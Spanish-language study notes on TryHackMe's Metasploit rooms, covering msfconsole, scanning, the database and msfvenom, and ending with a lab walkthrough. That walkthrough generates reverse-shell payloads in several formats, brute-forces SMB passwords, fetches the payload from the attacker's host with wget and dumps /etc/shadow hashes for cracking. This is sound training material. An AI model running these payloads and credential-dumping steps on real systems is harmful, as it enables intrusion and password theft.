---
title: Metasploit
nav_order: 7
---

# Metasploit: Introducción

Room de TryHackMe sobre el framework de explotación más usado.

## Introducción
- Metasploit soporta todas las fases de un pentest: desde recolección de información hasta post-explotación.
- **Dos versiones principales:**
  - **Metasploit Pro:** versión comercial, con GUI, que facilita automatización y gestión de tareas.
  - **Metasploit Framework:** versión open-source de línea de comandos. Es la que usa esta room (viene en el AttackBox y en la mayoría de distros de pentesting).
- Sirve para recolección de info, escaneo, explotación, desarrollo de exploits y post-explotación. También para investigación de vulnerabilidades.
- **Componentes principales:**
  - **msfconsole:** la interfaz de línea de comandos principal.
  - **Modules (módulos):** exploits, scanners, payloads, etc.
  - **Tools:** herramientas independientes como `msfvenom`, `pattern_create` y `pattern_offset`. En esta room se cubre `msfvenom`; los otros dos son para desarrollo de exploits (fuera del alcance).

## Módulos
- Se arranca la consola con `msfconsole`. Los **módulos** son componentes que hacen una tarea específica (explotar, escanear, fuerza bruta, etc.).
- **Conceptos clave:**
  - **Exploit:** código que aprovecha una vulnerabilidad del objetivo.
  - **Vulnerabilidad:** fallo de diseño, código o lógica en el objetivo.
  - **Payload:** código que corre en el objetivo para lograr el objetivo del atacante (shell, leer datos, etc.).
- **Categorías de módulos:**
  - **Auxiliary:** soporte (scanners, crawlers, fuzzers).
  - **Encoders:** codifican exploit/payload para evadir antivirus de firmas (éxito limitado).
  - **Evasion:** intentan directamente evadir el antivirus.
  - **Exploits:** organizados por sistema objetivo.
  - **NOPs:** "No Operation" (`0x90` en x86), relleno para tamaños de payload consistentes.
  - **Payloads:** código que corre en el objetivo. Subtipos:
    - **Adapters:** envuelven singles para convertirlos a otro formato (ej. comando PowerShell).
    - **Singles:** autocontenidos, no descargan nada extra.
    - **Stagers:** establecen el canal entre Metasploit y el objetivo (suben un stager pequeño que descarga el resto).
    - **Stages:** lo que descarga el stager; permite payloads más grandes.
  - **Post:** módulos de post-explotación.
- **Single vs staged por el nombre:**
  - `generic/shell_reverse_tcp` → **single/inline** (`_` entre `shell` y `reverse`).
  - `windows/x64/shell/reverse_tcp` → **staged** (`/` entre `shell` y `reverse`).
- En el AttackBox los módulos están en `/opt/metasploit-framework/embedded/framework/modules`.

## msfconsole (comandos principales)
- Se lanza con `msfconsole`; el prompt pasa a `msf6`. Funciona como shell de Linux (`ls`, `ping`, `clear`), pero **no** soporta redirección de salida (`help > help.txt` falla).
- **Comandos útiles:**
  - `help` / `help <comando>` — ayuda general o de un comando.
  - `history` — comandos escritos antes.
  - **Tab** — autocompleta comandos y módulos.
- **Manejo por contexto:** al cambiar de módulo se pierden los parámetros seteados (salvo variables globales con `-g`).
  - `use <módulo>` o `use <número>` — entra al contexto de un módulo. Los comandos de Linux siguen funcionando (no "entrás" a una carpeta).
  - `show options` — parámetros del módulo (ej. exploit pide `RHOSTS`/`RPORT`; módulo post pide `SESSION`).
  - `show <tipo>` — lista módulos (`show payloads` dentro de un exploit lista los compatibles).
  - `back` — sale del contexto.
  - `info` / `info <ruta>` — info detallada (autor, fuentes, descripción).
- **`search`:** busca por CVE, nombre o sistema.
  - Columna **"rank"** = fiabilidad del exploit (uno de rank bajo puede andar; uno excelente puede fallar o tirar el objetivo).
  - Filtros: `search type:auxiliary telnet`, `search cve:2009 type:exploit`, `platform`.
- **EternalBlue (MS17-010):** exploit de SMBv1 atribuido a la NSA, filtrado por Shadow Brokers (abr 2017) y usado en WannaCry (may 2017).

## Parámetros y ejecución de módulos
- Setear parámetros: `set PARAMETER VALUE`. Usar siempre `show options` para ver los requeridos.
- **Los 5 prompts:**
  - `root@...:~#` — sistema normal (sin comandos de Metasploit).
  - `msf6 >` — msfconsole, sin contexto.
  - `msf6 exploit(...) >` — contexto de un módulo.
  - `meterpreter >` — agente Meterpreter cargado en el objetivo.
  - `C:\Windows\system32>` — shell directa en el objetivo.
- Ojo con los valores por defecto (ej. `RPORT 80` cuando el objetivo usa 8080).
- **Parámetros comunes:**
  - `RHOSTS` — IP(s) del objetivo (IP, rango, CIDR o `file:/ruta/targets.txt`).
  - `RPORT` — puerto del objetivo.
  - `PAYLOAD` — payload a usar.
  - `LHOST` — IP de la máquina atacante.
  - `LPORT` — puerto local para la reverse shell.
  - `SESSION` — ID de conexión (para módulos post).
- **Limpiar:** `unset PARAMETER` (uno), `unset all` (todos).
- **Globales:** `setg PARAMETER VALUE` (persiste entre módulos), `unsetg PARAMETER` (limpia).
- **Ejecutar:**
  - `exploit` — lanza el módulo. `run` es alias (mejor para no-exploits).
  - `exploit -z` — ejecuta y manda la sesión al background al abrirse.
  - `check` — verifica si el objetivo es vulnerable sin explotarlo (si el módulo lo soporta).
- **Sesiones** (canal con el objetivo al explotar con éxito):
  - `background` o `CTRL+Z` — manda la sesión al background.
  - `sessions` — lista sesiones activas.
  - `sessions -i <id>` — interactúa con una sesión.

---

# Metasploit: Exploitation

Room de TryHackMe sobre escaneo, base de datos, msfvenom y explotación con Metasploit.

## Introducción
- Temas de la room:
  - Escanear objetivos con Metasploit.
  - Usar la función de base de datos.
  - Hacer vulnerability scanning con Metasploit.
  - Explotar servicios vulnerables.
  - Usar `msfvenom` para crear payloads y obtener una sesión Meterpreter.
- **Wordlist del AttackBox** (para fuerza bruta): `/usr/share/wordlists/MetasploitRoom/MetasploitWordlist.txt`.
- Se arranca con `msfconsole`.

## Scanning
- **Port scanning:** `search portscan` lista los módulos (`portscan/tcp`, `/syn`, `/ack`, `/xmas`).
  - Opciones: `CONCURRENCY`, `PORTS`, `RHOSTS`, `THREADS` (más threads = más rápido).
  - Ojo: `PORTS 1-1000` **no** equivale a Nmap (Nmap = los 1000 más usados; Metasploit = del 1 al 10000).
  - No es lo más rápido para escanear; para velocidad, Nmap.
- **Nmap desde msfconsole:** `nmap -sS <IP>` directo en el prompt.
- **UDP:** `scanner/discovery/udp_sweep` identifica rápido servicios UDP (DNS, NetBIOS).
- **SMB:** módulos auxiliary útiles → `smb_version`, `smb_enumshares`.
- **NetBIOS:** el nombre del objetivo da pistas de su rol (ej. `CORP-DC`). Puede haber shares sin password o con passwords débiles.
- **Fuerza bruta SMB** (ej. password de un usuario):
  ```
  use auxiliary/scanner/smb/smb_login
  set RHOSTS <IP>
  set SMBUser <usuario>
  set PASS_FILE /usr/share/wordlists/MetasploitRoom/MetasploitWordlist.txt
  run
  ```
  La password válida aparece con `[+]`.

## Base de datos de Metasploit
- Sirve para gestionar engagements con varios objetivos (guarda hosts, servicios, resultados). En el AttackBox ya viene lista; en Kali hay que inicializarla.
- **Inicializar (solo Kali / instalación propia):**
  - `systemctl start postgresql` (en Docker: `service postgresql start`).
  - `sudo -u postgres msfdb init` (como root falla: "run msfdb as a non-root user").
  - Rehacer: `sudo -u postgres msfdb delete` y volver a init.
  - Verificar en msfconsole: `db_status` → "Connected to msf".
- **Workspaces** (aíslan proyectos):
  - `workspace` — lista (activo con `*`).
  - `workspace -a <nombre>` / `-d <nombre>` — crear / borrar.
  - `workspace <nombre>` — cambiar.
- **Comandos de DB:**
  - `db_nmap <opciones> <IP>` — corre nmap y guarda resultados (ej. `db_nmap -sV -p- <IP>`).
  - `hosts` / `services` — lista hosts / servicios guardados.
  - `hosts -R` — carga los hosts guardados en `RHOSTS` (usa todos si hay varios).
  - `services -S <texto>` — busca servicios en la DB (ej. `services -S netbios`).
  - `db_import` / `db_export`, `vulns`, `loot`, `notes`.
- **Flujo típico:** `db_nmap` (descubrir) → módulo de escaneo (vulns/puertos) → `hosts -R` (setear RHOSTS).
- **Low-hanging fruits:** HTTP (SQLi/RCE), FTP (login anónimo), SMB (MS17-010), SSH (credenciales débiles), RDP (BlueKeep / credenciales débiles).

## Vulnerability scanning
- Metasploit ayuda a encontrar **low-hanging fruit**: vulns fáciles de identificar/explotar para ganar un pie inicial (a veces root/admin).
- Depende mucho de escanear y hacer **fingerprint** del objetivo: cuanto mejor identificás servicios, más opciones te da Metasploit.
- **Flujo:** identificás un servicio (ej. VNC) → `search` lista módulos (payloads, post y scanners). Los scanners sirven ya en esta etapa aunque todavía no tengas un exploit.
  - `use auxiliary/scanner/vnc/` + Tab → lista scanners (`vnc_login`, `vnc_none_auth`, `ard_root_pw`).
  - `vnc_login` busca credenciales VNC por fuerza bruta.
- `info <módulo>` — uso, propósito, autor y opciones de cualquier módulo.

## Exploitation
- Flujo: `search` (encontrar exploit) → `info` (entenderlo) → `exploit`/`run` (lanzarlo). El éxito depende de conocer bien los servicios del target.
- **Payloads:**
  - La mayoría de exploits trae un payload por defecto.
  - `show payloads` — lista los compatibles.
  - `set payload <nº o nombre>` — lo elige.
  - Elegir uno que funcione puede ser prueba y error (firewall, AV, escritura de archivos, intérprete inexistente en el target).
  - Algunos payloads abren parámetros nuevos (`show options`). Un reverse pide al menos `LHOST` (+ `LPORT`, default 4444).
- **Sesiones** (shell/Meterpreter al explotar):
  - `CTRL+Z` manda al background, `CTRL+C` aborta.
  - `sessions` / `sessions -l` — lista.
  - `sessions -i <id>` — interactúa.
  - `sessions -h` — ayuda (`-K` mata todas, `-k <id>` una, `-u <id>` upgradea shell → Meterpreter, `-C` corre comando Meterpreter).
- **Ojo:** arrancar una Lab Machine nueva termina la anterior → **IP de target cambia**, hay que re-escanear (`db_nmap -sV <IP>`).


## Msfvenom (generación de payloads)
- Reemplazó a `msfpayload` y `msfencode`. Permite generar payloads en muchos formatos (PHP, exe, dll, elf, etc.) para distintos sistemas (Windows, Linux, Android, Apple, etc.).
- **Listar payloads:** `msfvenom -l payloads` (hay cientos). **Listar formatos de salida:** `msfvenom --list formats`.
- **Encoders (`-e`):** codifican el payload. **No** sirven de forma fiable para evadir antivirus modernos (su objetivo real es codificar, no ofuscar). Ej. `msfvenom -p php/meterpreter/reverse_tcp LHOST=<IP> -f raw -e php/base64`.
- **Payloads reverse:** todos necesitan un **handler** (`exploit/multi/handler`) escuchando del lado del atacante, con el **mismo** payload, `LHOST` y `LPORT`.
  - `LHOST` = IP de la máquina atacante. `LPORT` = puerto donde escucha el handler.
- **Handler (multi/handler):** recibe la conexión entrante ("catching a shell"). Soporta todos los payloads de Metasploit (shell normal o Meterpreter).
  ```
  use exploit/multi/handler
  set payload <mismo payload del msfvenom>
  set LHOST <IP atacante>
  set LPORT <puerto>
  run
  ```
  Si el payload era Meterpreter, el handler entrega una sesión Meterpreter.
- **Ejemplos de payloads por formato** (`LHOST` = atacante, `LPORT` = puerto del handler):
  - **Linux (elf):** `msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<IP> LPORT=<puerto> -f elf > rev_shell.elf`
    - El `.elf` es el equivalente al `.exe` de Windows. En el target: `chmod +x shell.elf` y luego `./shell.elf`.
  - **Windows (exe):** `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<puerto> -f exe > rev_shell.exe`
  - **PHP:** `msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<puerto> -f raw > rev_shell.php`
    - El `.php` generado viene **sin** la etiqueta `<?php` inicial comentada y **sin** `?>` al final → hay que editarlo para que sea un PHP válido.
  - **ASP:** `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<puerto> -f asp > rev_shell.asp`
  - **Python:** `msfvenom -p cmd/unix/reverse_python LHOST=<IP> LPORT=<puerto> -f raw > rev_shell.py`

## Práctica: payload .elf + post-explotación (Task 6)

### La idea en humano
El objetivo es entrar a una máquina Linux y, una vez adentro, robar los hashes de las contraseñas de sus usuarios. La jugada tiene dos actores:

- **Atacante** (mi Mac, o el AttackBox): acá armo el "anzuelo" (el payload `.elf`) y me quedo esperando la conexión.
- **Víctima** (la lab machine): acá ejecuto ese anzuelo. Al correrlo, la víctima **me llama de vuelta a mí** (por eso se llama *reverse shell*) y me entrega el control.

El truco mental: msfvenom y el handler son **dos puntas del mismo cable**. Lo que le pongo al payload (payload, `LHOST`, `LPORT`) tiene que ser idéntico en el handler, o la llamada cae en el vacío. Y el orden importa: **primero** dejo el handler escuchando, **después** ejecuto el payload en la víctima.

Cuando la conexión entra, caigo en una sesión **Meterpreter** (una shell con superpoderes) y desde ahí corro un módulo *post* que me vuelca los hashes de `/etc/shadow` sin tener que leer el archivo a mano.

> **Setup propio (sin AttackBox):** se puede hacer todo desde la Mac con la VPN de TryHackMe conectada (Tunnelblick). El `LHOST` es **mi IP dentro del túnel** (la interfaz `utun`, un `192.168.x.x` o `10.x`), no la IP pública ni la de la LAN. Que la IP pública no cambie al conectar la VPN es normal: TryHackMe usa split-tunnel.

### Los comandos (lo que funcionó)
1. **Generar el payload `.elf`** en el atacante (`LHOST` = mi IP de la VPN):
   ```
   msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<IP_atacante> LPORT=4444 -f elf > shell.elf
   ```
2. **Levantar el handler** en Metasploit — mismos payload/LHOST/LPORT que el msfvenom:
   ```
   use exploit/multi/handler
   set payload linux/x86/meterpreter/reverse_tcp
   set LHOST <IP_atacante>
   set LPORT 4444
   run
   ```
   Al dar `run` queda esperando: `Started reverse TCP handler on <IP>:4444`.
3. **Transferir el payload** a la víctima (servidor web temporal en el atacante + descarga en la víctima):
   ```
   # en el atacante, en la carpeta donde está shell.elf:
   python3 -m http.server 9000
   # en la víctima (por SSH):
   wget http://<IP_atacante>:9000/shell.elf
   ```
4. **Ejecutar en la víctima** → cae la sesión en el handler:
   ```
   chmod +x shell.elf
   ./shell.elf
   ```
   En el handler aparece `Meterpreter session 1 opened` y el prompt pasa a `meterpreter >`. (La terminal de la víctima puede quedar "colgada": es normal, el proceso mantiene la conexión viva).
5. **Dumpear hashes** con un módulo post, directo desde Meterpreter (usa la sesión actual sin setear `SESSION`):
   ```
   run post/linux/gather/hashdump
   ```
   Alternativa: `background` para volver a `msf >`, y luego `use post/linux/gather/hashdump` + `set SESSION <id>` + `run`.

### Leer el resultado
La salida trae una línea por usuario con formato de `/etc/shadow`:
```
usuario:$id$salt$hash:...
```
El `$id` dice el algoritmo (`$1`=MD5, `$5`=SHA-256, `$6`=SHA-512, `$y`=yescrypt). Ese valor completo (`$6$salt$hash...`) **es** el "password hash" del usuario. Si la pregunta pide "el hash del otro usuario", es el del usuario distinto al que usé para entrar. Metasploit además guarda un archivo *unshadowed* en `~/.msf4/loot/` listo para pasárselo a `hashcat`/`john` y crackearlo.

### ¿Por qué entré como root? (nota conceptual importante)
Duda típica: "si tuve que entrar por SSH y hacer `sudo su` para correr el `.elf`, ¿cuál es la gracia?". La room **regala el acceso a propósito** — es un atajo pedagógico, no un escenario realista.

- **Lo que la room enseña:** la cadena de **post-explotación** (msfvenom → handler → Meterpreter → módulo post). Para practicar eso en aislamiento, te saltean la parte difícil (conseguir ejecución de código) y te ponen directo adentro.
- **En la vida real NO tenés SSH ni root.** El payload (`.elf`/`.exe`/`.php`) es "la carga" que entregás una vez que encontraste **otra** vía para ejecutar código: subida de archivos vulnerable, RCE en un servicio, cron/binario mal configurado, ingeniería social, etc. La vulnerabilidad es "el cañón"; la room te lo prestó gratis.
- **El `.elf` NO necesita root para correr.** Cualquier usuario puede ejecutarlo; la sesión Meterpreter hereda los privilegios de quien lo ejecutó. Correrlo como root fue solo porque la consigna lo pidió para simplificar.
- **Dónde SÍ hizo falta root:** leer `/etc/shadow` (de donde salen los hashes) está restringido a root. Por eso `post/linux/gather/hashdump` necesita privilegios altos. Con un usuario normal daría permiso denegado.

**El flujo real completo** (la room saltea el paso 3 con el `sudo su`):
```
1. Encontrar una vuln  → ejecutar el payload (como usuario normal)
2. Caer en Meterpreter (privilegios bajos)
3. ESCALAR privilegios → pasar de usuario normal a root   ← el corazón de rooms más avanzadas
4. Recién ahí, dumpear hashes y demás acciones que piden root
```

---
